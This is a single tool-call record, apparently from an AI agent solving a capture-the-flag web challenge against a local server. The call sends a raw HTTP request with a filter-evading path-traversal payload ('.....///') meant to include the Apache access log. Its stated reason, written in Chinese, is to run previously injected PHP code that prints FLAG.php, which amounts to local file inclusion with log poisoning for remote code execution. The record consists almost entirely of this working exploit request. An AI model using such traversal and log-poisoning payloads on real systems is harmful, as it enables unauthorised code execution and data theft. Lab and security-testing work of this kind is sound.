# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"通过遍历包含 Apache 访问日志，执行注入的 PHP 代码回显 FLAG.php 源码","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"max-body-size":300,"packet":"GET /post.php?id=.....///.....///.....///.....///var/log/apache2/access.log HTTP/1.1\r\nHost: 127.0.0.1:32987\r\nConnection: close\r\n\r\n","regexp-match":"XFLAGX:[^\\r\\n\u003c]*","timeout":20},"identifier":"include_accesslog_exec"}
```

